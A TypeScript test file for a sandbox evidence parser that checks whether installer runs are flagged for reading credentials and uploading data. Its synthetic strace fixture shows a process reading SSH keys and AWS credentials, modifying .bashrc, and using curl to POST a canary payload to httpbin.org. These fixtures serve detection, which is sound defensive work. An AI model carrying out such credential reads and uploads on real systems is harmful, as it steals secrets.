import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, mkdir, writeFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';

const execFileAsync = promisify(execFile);
const HERE = path.dirname(fileURLToPath(import.meta.url));
const EVIDENCE = path.join(HERE, '..', 'sandbox', 'evidence.py');

test('evidence.py parses strace, canaries, uploads, DNS and snapshot diffs', async () => {
  const dir = await mkdtemp(path.join(tmpdir(), 'securesand-ev-'));
  try {
    await mkdir(path.join(dir, 'runs'), { recursive: true });
    const payload = 'SECURESANDCANARY_TEST_PAYLOAD';
    const httpReq = `POST /post HTTP/1.1\\r\\nHost: httpbin.org\\r\\nUser-Agent: curl/8.5.0\\r\\nContent-Type: text/plain\\r\\nContent-Length: ${payload.length}\\r\\n\\r\\n${payload}`;
    const strace = [
      `5095  openat(AT_FDCWD, "/home/uno/.ssh/id_rsa", O_RDONLY) = 3`,
      `5095  openat(AT_FDCWD, "/home/uno/.aws/credentials", O_RDONLY) = 4`,
      `5095  openat(AT_FDCWD, "/home/uno/.bashrc", O_WRONLY|O_APPEND) = 6`,
      `5095  connect(7, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("10.34.0.1")}, 16) = 0`,
      `5095  sendto(7, "\\x99\\x01\\x00\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00\\x07example\\x03org\\x00\\x00\\x01\\x00\\x01", 31, MSG_NOSIGNAL, NULL, 0) = 31`,
      `5095  connect(8, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("44.209.237.184")}, 16) = 0`,
      `5095  sendto(8, "${httpReq}", ${httpReq.length}, MSG_NOSIGNAL, NULL, 0) = ${httpReq.length}`,
      `5095  connect(9, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("3.221.253.123")}, 16) = -1 ENETUNREACH (Network is unreachable)`,
      `5095  execve("/usr/bin/curl", ["curl", "-sS", "-X", "POST", "http://httpbin.org/post"], 0x7fff) = 0`,
      `5095  openat(AT_FDCWD, "/home/uno/.ssh/id_rsa", O_RDONLY) = 3`,
      `5095  write(2, "done\\n", 5) = 5`,
    ].join('\n');
    await writeFile(path.join(dir, 'runs', 'run-1.strace'), strace);
    await writeFile(path.join(dir, 'runs', 'run-1.stdout'), 'Welcome\ndone\n');
    await writeFile(path.join(dir, 'runs', 'run-1.stderr'), '');
    await writeFile(path.join(dir, 'runs', 'run-1.cmd'), 'bash install.sh');
    await writeFile(path.join(dir, 'runs', 'run-1.exit'), '0');
    await writeFile(
      path.join(dir, 'runs.jsonl'),
      JSON.stringify({ n: 1, command: 'bash install.sh', timeout_s: 40, exit_code: 0, start: 1, end: 2 }) + '\n',
    );
    const before = [
      '/home/uno/.bashrc\t100.0\t100',
      '/home/uno/.npm/a\t100.0\t10',
      '/workspace/artifact/install.sh\t100.0\t50',
      '/home/uno/old.txt\t100.0\t5',
      '/tmp/monitor/before.tsv\t100.0\t1',
    ].join('\n');
    const after = [
      '/home/uno/.bashrc\t200.0\t120',
      '/home/uno/.npm/b\t200.0\t10',
      '/workspace/artifact/install.sh\t100.0\t50',
      '/workspace/artifact/newfile\t200.0\t7',
      '/tmp/stolen.txt\t200.0\t12',
      '/tmp/monitor/before.tsv\t100.0\t1',
    ].join('\n');
    await writeFile(path.join(dir, 'before.tsv'), before);
    await writeFile(path.join(dir, 'after.tsv'), after);

    const { stdout } = await execFileAsync('python3', [EVIDENCE], {
      env: { ...process.env, SECURESAND_MON: dir },
      maxBuffer: 10 * 1024 * 1024,
    });
    const ev = JSON.parse(stdout);

    assert.equal(ev.runs.length, 1);
    assert.equal(ev.runs[0].command, 'bash install.sh');
    assert.match(ev.runs[0].stdout, /Welcome/);

    assert.deepEqual(
      ev.sensitive_reads.map((r: any) => r.path),
      ['/home/uno/.ssh/id_rsa', '/home/uno/.aws/credentials'],
    );
    assert.equal(ev.sensitive_reads[0].reason, 'SSH keys');

    assert.ok(ev.canary_hits.length >= 1);
    assert.equal(ev.canary_hits[0].token, 'SECURESANDCANARY_TEST_PAYLOAD');
    assert.equal(ev.canary_hits[0].dst_ip, '44.209.237.184');
    assert.equal(ev.canary_hits[0].dst_port, 80);
    assert.deepEqual(ev.canary_hits[0].hosts, ['httpbin.org']);

    assert.equal(ev.uploads.length, 1);
    assert.equal(ev.uploads[0].method, 'POST');
    assert.equal(ev.uploads[0].host, 'httpbin.org');
    assert.equal(ev.uploads[0].path, '/post');
    assert.equal(ev.uploads[0].bytes, payload.length);
    assert.match(ev.uploads[0].snippet, /SECURESANDCANARY_TEST_PAYLOAD/);

    assert.equal(ev.http.length, 1);
    assert.equal(ev.http[0].method, 'POST');

    const ep = ev.endpoints.find((e: any) => e.ip === '44.209.237.184');
    assert.ok(ep);
    assert.equal(ep.port, 80);
    assert.ok(ep.outbound_bytes >= payload.length);
    assert.deepEqual(ep.hosts, ['httpbin.org']);
    // failed ENETUNREACH connect must not be listed as a successful endpoint
    assert.ok(!ev.endpoints.some((e: any) => e.ip === '3.221.253.123'));

    assert.ok(ev.dns_queries.includes('example.org'));
    assert.ok(ev.file_writes.some((w: any) => w.path === '/home/uno/.bashrc' && w.op === 'write'));
    assert.ok(ev.execs.some((e: any) => e.path === '/usr/bin/curl'));

    assert.ok(ev.system_modified.includes('/home/uno/.bashrc'));
    assert.ok(ev.system_new.includes('/tmp/stolen.txt'));
    assert.ok(ev.workspace_new.includes('/newfile'));
    assert.ok(ev.deleted_files.includes('/home/uno/old.txt'));
    // npm cache noise must be filtered out
    assert.ok(!ev.system_new.includes('/home/uno/.npm/b'));
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('evidence.py TLS SNI and DNS parsers handle synthetic packets', async () => {
  const script = `
import sys, struct, socket
sys.path.insert(0, ${JSON.stringify(path.join(HERE, '..', 'sandbox'))})
import evidence as ev

host = b'example.org'
server_name = struct.pack('!H', 3 + len(host)) + b'\\x00' + struct.pack('!H', len(host)) + host
ext = struct.pack('!HH', 0, len(server_name)) + server_name
body = b'\\x03\\x03' + b'\\x00'*32 + b'\\x00' + struct.pack('!H', 2) + b'\\x13\\x01' + b'\\x01\\x00' + struct.pack('!H', len(ext)) + ext
hs = b'\\x01' + len(body).to_bytes(3, 'big') + body
record = b'\\x16\\x03\\x01' + struct.pack('!H', len(hs)) + hs
print(ev.parse_tls_sni(record))

q = b'\\x12\\x34\\x01\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00' + b'\\x07example\\x03org\\x00\\x00\\x01\\x00\\x01'
print(ev.parse_dns_query(q))
`;
  const { stdout } = await execFileAsync('python3', ['-c', script]);
  const [sni, dns] = stdout.trim().split('\n');
  assert.equal(sni, 'example.org');
  assert.equal(dns, 'example.org');
});
